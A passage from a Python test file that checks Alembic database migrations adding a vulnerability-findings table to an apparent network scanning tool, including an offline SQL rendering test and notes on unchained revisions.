                mod.upgrade()
        insp = inspect(eng)
        assert "vulnerability_findings" in insp.get_table_names()
        cols = {c["name"] for c in insp.get_columns("vulnerability_findings")}
        assert cols == {"id", "scan_id", "device_id", "host", "port", "protocol",
                        "template_id", "name", "severity", "description", "matched_at",
                        "reference", "remediation", "created_at"}, cols
        assert "vulnerability_scan" in {c["name"] for c in insp.get_columns("scans")}
        idx = {i["name"] for i in insp.get_indexes("vulnerability_findings")}
        assert {"ix_vulnerability_findings_scan_id", "ix_vulnerability_findings_device_id",
                "ix_vulnerability_findings_severity",
                "ix_vulnerability_findings_template_id"} <= idx
        with ctx.begin_transaction():
            with Operations.context(ctx):
                mod.downgrade()
        insp = inspect(eng)
        assert "vulnerability_findings" not in insp.get_table_names()
        assert "vulnerability_scan" not in {c["name"] for c in insp.get_columns("scans")}


def test_migration_chain_renders_offline_including_0003(tmp_path):
    """`alembic upgrade 0003 --sql` renders the 0001->0003 chain
    without a live DB (offline mode only renders SQL, so 0002's
    Postgres-only ALTER TYPE is text, not execution). Proves the chain
    loads and 0003 is reachable from 0002.

    NOTE: this targets 0003 explicitly, NOT `head`. Sibling revisions
    0011-0015 (down_revision=None, "COORDINATOR: wire chain at
    integration") and 000X (branched off 0002) are deliberately
    unchained, so `alembic upgrade head` is ambiguous until the
    coordinator wires the full chain — `alembic upgrade head` fails
    with "Multiple head revisions are present" (found in pass 2,
    2026-11-28). That is a DEPLOY BLOCKER for the coordinator, not a
    defect in 0003; see the project notes. This test proves 0003 itself."""
    alembic_bin = shutil.which("alembic")
    if not alembic_bin:
        # Fall back to the current interpreter's module (the venv's
        # bin/ is usually not on PATH when pytest runs).
        alembic_bin = None
    env = dict(os.environ)
    env["DATABASE_URL"] = "sqlite:////tmp/mosnic_alembic_offline.db"
    cmd = ([alembic_bin] if alembic_bin else
           [sys.executable, "-m", "alembic"]) + ["upgrade", "0003", "--sql"]
    proc = subprocess.run(
        cmd, cwd=str(ROOT / "backend"), env=env, capture_output=True, text=True)
    assert proc.returncode == 0, proc.stderr[-2000:]
    assert "CREATE TABLE vulnerability_findings" in proc.stdout
    assert "vulnerability_scan" in proc.stdout
